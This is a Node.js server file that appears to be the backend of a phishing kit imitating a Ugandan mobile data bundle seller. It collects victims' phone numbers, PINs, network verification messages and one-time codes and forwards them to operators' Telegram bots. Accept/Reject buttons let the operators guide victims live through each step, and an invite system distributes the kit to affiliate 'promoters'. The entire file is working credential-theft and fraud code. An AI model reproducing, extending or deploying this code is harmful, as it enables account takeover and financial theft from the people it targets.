const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const DEFAULT_BOT_TOKEN = (
  process.env.BOT_TOKEN ||
  process.env.TELEGRAM_BOT_TOKEN ||
  ""
).trim();

const DEFAULT_CHAT_IDS = (
  process.env.CHAT_ID ||
  process.env.TELEGRAM_CHAT_ID ||
  ""
)
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

// Set ADMIN_SECRET in environment variables and send it via x-admin-secret header.
const ADMIN_SECRET = (process.env.ADMIN_SECRET || "").trim();
const WEBHOOK_SECRET = (process.env.WEBHOOK_SECRET || ADMIN_SECRET || "").trim();

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

// Use Render Persistent Disk when mounted (e.g. /var/data), falling back to local app folder
const PERSISTENT_DIR = (
  process.env.DATA_DIR ||
  (fs.existsSync("/var/data") ? "/var/data" : __dirname)
).trim();

fs.mkdirSync(PERSISTENT_DIR, { recursive: true });
const DATA_FILE = path.join(PERSISTENT_DIR, "data.json");

if (process.env.NODE_ENV === "production" && PERSISTENT_DIR === __dirname) {
  console.warn(
    "WARNING: DATA_DIR is using __dirname; invites and promoters will reset on free/ephemeral instances."
  );
}

let state = {
  invites: {},   // code -> { createdAt, used: false, usedAt: null, claimedByPromoterId: null }
  promoters: {}  // promoterId -> { botToken, chatId, inviteCode }
};

function sanitizeKey(raw = "") {
  return String(raw)
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "");
}

function getWebhookSecret(key) {
  if (!WEBHOOK_SECRET) return undefined;
  return crypto
    .createHmac("sha256", WEBHOOK_SECRET)
    .update(String(key))
    .digest("hex")
    .slice(0, 64);
}

function loadState() {
  state = { invites: {}, promoters: {} };

  if (process.env.INVITE_CODES) {
    process.env.INVITE_CODES.split(",")
      .map((c) => c.trim().toLowerCase())
      .filter(Boolean)
      .forEach((code) => {
        state.invites[code] = {
          createdAt: Date.now(),
          used: false,
          usedAt: null,
          claimedByPromoterId: null,
        };
      });
  }

  try {
    if (fs.existsSync(DATA_FILE)) {
      const saved = JSON.parse(fs.readFileSync(DATA_FILE, "utf8"));
      if (saved.invites) state.invites = { ...state.invites, ...saved.invites };
      if (saved.promoters) state.promoters = { ...state.promoters, ...saved.promoters };
    }
  } catch (err) {
    console.error("Failed to read data.json:", err.message);
  }

  // Keep PROMOTERS unset once persistent disk/DB is active so env values don't overwrite newer keys.
  if (process.env.PROMOTERS) {
    try {
      const envPromoters = JSON.parse(process.env.PROMOTERS);
      for (const [k, v] of Object.entries(envPromoters)) {
        if (v && v.botToken && v.chatId) {
          const cleanKey = sanitizeKey(k);
          if (cleanKey) {
            state.promoters[cleanKey] = {
              botToken: String(v.botToken).trim(),
              chatId: String(v.chatId).trim(),
              inviteCode: v.inviteCode || null,
            };
          }
        }
      }
    } catch (err) {
      console.error("Failed to parse PROMOTERS env:", err.message);
    }
  }
}

function saveState() {
  try {
    const tmpFile = `${DATA_FILE}.tmp`;
    fs.writeFileSync(tmpFile, JSON.stringify(state, null, 2), "utf8");
    fs.renameSync(tmpFile, DATA_FILE);
  } catch (err) {
    console.error("Failed to write data.json:", err.message);
  }
}

loadState();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();
const SESSION_TTL_MS = 2 * 60 * 60 * 1000;

setInterval(() => {
  const cutoff = Date.now() - SESSION_TTL_MS;
  for (const [id, sess] of sessions.entries()) {
    if ((sess.updatedAt || 0) < cutoff) {
      sessions.delete(id);
    }
  }
}, 15 * 60 * 1000).unref();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

// Strict isolation: promoter submissions ONLY route to that promoter's bot & chat.
function getBotConfig(promoterId) {
  const key = sanitizeKey(promoterId);
  if (key && key !== "default") {
    const p = state.promoters[key];
    if (p && p.botToken && p.chatId) {
      const chatIds = String(p.chatId)
        .split(",")
        .map((id) => id.trim())
        .filter(Boolean);
      return {
        promoterId: key,
        botToken: p.botToken.trim(),
        chatIds,
        isolated: true,
      };
    }
    return {
      promoterId: key,
      botToken: "",
      chatIds: [],
      isolated: true,
      missing: true,
    };
  }

  return {
    promoterId: "default",
    botToken: DEFAULT_BOT_TOKEN,
    chatIds: DEFAULT_CHAT_IDS,
    isolated: false,
    missing: !DEFAULT_BOT_TOKEN || DEFAULT_CHAT_IDS.length === 0,
  };
}

async function callTelegram(botToken, method, body) {
  if (!botToken) {
    console.warn(`BOT_TOKEN missing for method ${method}`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, JSON.stringify(data));
  }
  return data;
}

async function registerWebhookForPromoter(key, botToken) {
  const cleanKey = sanitizeKey(key);
  if (!cleanKey || !botToken) return null;
  const webhookUrl = `${PUBLIC_URL}/telegram/webhook/${encodeURIComponent(cleanKey)}`;
  const secretToken = getWebhookSecret(cleanKey);
  const payload = secretToken
    ? { url: webhookUrl, secret_token: secretToken }
    : { url: webhookUrl };
  const res = await callTelegram(botToken.trim(), "setWebhook", payload);
  console.log(`Promoter [${cleanKey}] webhook setup:`, webhookUrl, JSON.stringify(res));
  return res;
}

async function registerAllWebhooks() {
  if (DEFAULT_BOT_TOKEN) {
    const defaultUrl = `${PUBLIC_URL}/telegram/webhook/default`;
    const secretToken = getWebhookSecret("default");
    const payload = secretToken
      ? { url: defaultUrl, secret_token: secretToken }
      : { url: defaultUrl };
    const res = await callTelegram(DEFAULT_BOT_TOKEN, "setWebhook", payload);
    console.log("Default webhook setup:", defaultUrl, JSON.stringify(res));
  }

  for (const [key, cfg] of Object.entries(state.promoters)) {
    if (cfg && cfg.botToken) {
      await registerWebhookForPromoter(key, cfg.botToken);
    }
  }
}

async function sendApprovalCard(botConfig, sessionId, step, htmlText, copyCodeText = null) {
  const approvalRow = [
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ];

  const cleanCopy = copyCodeText ? String(copyCodeText).trim() : "";
  const byteLen = Buffer.byteLength(cleanCopy, "utf8");
  const hasValidCopy = cleanCopy.length > 0 && byteLen <= 240;

  const fullKeyboard = hasValidCopy
    ? [[{ text: "📋 Copy Code", copy_text: { text: cleanCopy } }], approvalRow]
    : [approvalRow];

  for (const chatId of botConfig.chatIds) {
    const res = await callTelegram(botConfig.botToken, "sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: fullKeyboard },
    });

    // Fallback: if Telegram rejects copy_text or HTML formatting, resend with Accept/Reject buttons
    if (!res || !res.ok) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: htmlText.replace(/<\/?code>/g, ""),
        reply_markup: { inline_keyboard: [approvalRow] },
      });
    }
  }
}

// Generate a single-use promoter invite link
app.get("/api/create-invite", (req, res) => {
  const provided = String(
    req.headers["x-admin-secret"] || req.query.secret || ""
  ).trim();
  if (!ADMIN_SECRET || provided !== ADMIN_SECRET) {
    return res.status(401).json({ ok: false, error: "Unauthorized" });
  }

  const code = crypto.randomBytes(12).toString("hex");
  state.invites[code] = {
    createdAt: Date.now(),
    used: false,
    usedAt: null,
    claimedByPromoterId: null,
  };
  saveState();

  return res.json({
    ok: true,
    code,
    inviteUrl: `${PUBLIC_URL}/?invite=${code}`,
  });
});

// Check whether a single-use invite code is still valid and unused
app.get("/api/check-invite", (req, res) => {
  const code = sanitizeKey(req.query.code || "");
  if (!code || !state.invites[code]) {
    return res.json({ ok: false, valid: false, reason: "Invalid invite link." });
  }
  if (state.invites[code].used) {
    return res.json({
      ok: true,
      valid: false,
      reason: "This single-use invite link has already been used and cannot be shared.",
    });
  }
  return res.json({ ok: true, valid: true });
});

// Claim a single-use invite link and connect the promoter's independent bot
app.post("/api/register-promoter", async (req, res) => {
  const { inviteCode, botToken, chatId, customKey } = req.body || {};
  const cleanInvite = sanitizeKey(inviteCode || "");
  const cleanToken = String(botToken || "").trim();
  const cleanChatId = String(chatId || "").trim();

  if (!cleanInvite || !state.invites[cleanInvite]) {
    return res.status(400).json({ ok: false, error: "Invalid or missing single-use invite code." });
  }

  if (state.invites[cleanInvite].used) {
    return res.status(403).json({
      ok: false,
      error: "This invite link has already been used and cannot be shared.",
    });
  }

  if (!cleanToken || !cleanToken.includes(":")) {
    return res.status(400).json({ ok: false, error: "Enter a valid Telegram Bot Token." });
  }
  if (!cleanChatId) {
    return res.status(400).json({ ok: false, error: "Enter your Telegram Chat ID." });
  }

  const me = await callTelegram(cleanToken, "getMe", {});
  if (!me || !me.ok) {
    return res.status(400).json({
      ok: false,
      error: "Invalid Bot Token. Telegram rejected it.",
    });
  }

  if (state.invites[cleanInvite].used) {
    return res.status(403).json({
      ok: false,
      error: "This invite link was just claimed by someone else.",
    });
  }

  let key = sanitizeKey(customKey);
  if (!key || key === "default" || state.promoters[key]) {
    key = "p_" + crypto.randomBytes(6).toString("hex");
  }

  state.promoters[key] = {
    botToken: cleanToken,
    chatId: cleanChatId,
    inviteCode: cleanInvite,
  };

  // Burn the single-use invite permanently
  state.invites[cleanInvite].used = true;
  state.invites[cleanInvite].usedAt = Date.now();
  state.invites[cleanInvite].claimedByPromoterId = key;

  saveState();
  await registerWebhookForPromoter(key, cleanToken);

  const chatIds = cleanChatId
    .split(",")
    .map((id) => id.trim())
    .filter(Boolean);

  const shareUrl = `${PUBLIC_URL}/?ref=${encodeURIComponent(key)}`;

  for (const cid of chatIds) {
    await callTelegram(cleanToken, "sendMessage", {
      chat_id: cid,
      text:
        `✅ <b>Your Independent Bot is Connected!</b>\n\n` +
        `Bot: @${escapeHtml(me.result?.username || "bot")}\n` +
        `Customer Link: <code>${escapeHtml(shareUrl)}</code>\n\n` +
        `All submissions from your customers will arrive here only.`,
      parse_mode: "HTML",
    });
  }

  return res.json({
    ok: true,
    promoterId: key,
    botUsername: me.result?.username || "",
    shareUrl,
  });
});

app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    promoterId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const botConfig = getBotConfig(promoterId);
  if (botConfig.missing || !botConfig.botToken || botConfig.chatIds.length === 0) {
    return res.status(400).json({
      ok: false,
      error: "Promoter bot is not configured or expired after restart.",
    });
  }

  const existing = sessions.get(sessionId) || {};

  if (step === "resend_yello" || step === "resend_otp") {
    const label = step === "resend_yello" ? "Verification Message (Y'ello)" : "OTP Code";
    const relayText =
      `🔄 Resend is requested (${label})\n` +
      `📞 ${phone || existing.phone || "N/A"}\n` +
      `🔐 ${pin || existing.pin || "N/A"}`;

    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: relayText,
      });
    }
    return res.json({ ok: true, relayed: true });
  }

  sessions.set(sessionId, {
    ...existing,
    sessionId,
    promoterId: botConfig.promoterId,
    step,
    status: "pending",
    plan: plan || existing.plan,
    data: data || existing.data,
    price: price || existing.price,
    phone: phone || existing.phone,
    pin: pin || existing.pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "yello_message") {
    const htmlCard =
      `📞 <code>${escapeHtml(phone || existing.phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || existing.pin || "")}</code>\n` +
      `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

    await sendApprovalCard(botConfig, sessionId, step, htmlCard, verificationMessage || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "details_confirmation") {
      plainText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (["payment_details", "details_confirmation", "otp_verification"].includes(step)) {
    const htmlCard = plainText
      .split("\n")
      .map((line) => escapeHtml(line))
      .join("\n");
    await sendApprovalCard(botConfig, sessionId, step, htmlCard, null);
  } else {
    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: plainText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post(["/telegram/webhook", "/telegram/webhook/:promoterId"], async (req, res) => {
  const promoterParam = req.params.promoterId || "default";
  const expectedSecret = getWebhookSecret(promoterParam);
  const incomingSecret = req.headers["x-telegram-bot-api-secret-token"];
  if (expectedSecret && incomingSecret !== expectedSecret) {
    return res.sendStatus(401);
  }

  const callback = req.body?.callback_query;

  if (callback && callback.data) {
    const parts = callback.data.split(":");
    const action = parts[0];
    const step = parts[parts.length - 1];
    const sessionId = parts.slice(1, -1).join(":");

    const session = sessions.get(sessionId);
    const botConfig = getBotConfig(session?.promoterId || promoterParam);

    if (session && botConfig.botToken) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    if (botConfig.botToken) {
      await callTelegram(botConfig.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: `Marked as ${label}`,
      });

      if (callback.message) {
        const currentText = callback.message.text || "";
        await callTelegram(botConfig.botToken, "editMessageText", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,
          text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
          parse_mode: "HTML",
          reply_markup: { inline_keyboard: [] },
        });
      }
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT} (data file: ${DATA_FILE})`);
  await registerAllWebhooks();
});
